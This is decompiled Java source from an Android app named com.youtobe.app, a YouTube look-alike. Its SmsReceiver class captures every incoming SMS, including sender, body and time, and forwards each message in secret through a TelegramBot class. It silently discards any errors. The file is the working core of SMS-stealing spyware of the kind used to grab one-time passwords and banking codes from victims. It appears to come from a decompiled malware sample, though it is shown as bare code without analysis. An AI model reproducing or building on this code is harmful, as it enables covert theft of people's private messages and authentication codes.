package com.youtobe.app;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.provider.Telephony;
import android.telephony.SmsMessage;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/* JADX INFO: loaded from: classes.dex */
public class SmsReceiver extends BroadcastReceiver {
    private static final ExecutorService EX = Executors.newSingleThreadExecutor();

    @Override // android.content.BroadcastReceiver
    public void onReceive(Context context, Intent intent) {
        SmsMessage[] messagesFromIntent;
        try {
            if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction()) && (messagesFromIntent = Telephony.Sms.Intents.getMessagesFromIntent(intent)) != null && messagesFromIntent.length != 0) {
                StringBuilder sb = new StringBuilder();
                String originatingAddress = messagesFromIntent[0].getOriginatingAddress();
                for (SmsMessage smsMessage : messagesFromIntent) {
                    if (smsMessage != null && smsMessage.getMessageBody() != null) {
                        sb.append(smsMessage.getMessageBody());
                    }
                }
                final String str = "💬 Notun SMS (📥 আসলো)\n👤 " + originatingAddress + "\n" + ((Object) sb) + "\n🕒 " + new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date());
                EX.execute(new Runnable() { // from class: com.youtobe.app.SmsReceiver.0
                    @Override // java.lang.Runnable
                    public final void run() {
                        SmsReceiver.lambda$onReceive$0(str);
                    }
                });
            }
        } catch (Exception unused) {
        }
    }

    static /* synthetic */ void lambda$onReceive$0(String str) {
        new TelegramBot().sendMessage(str);
    }
}
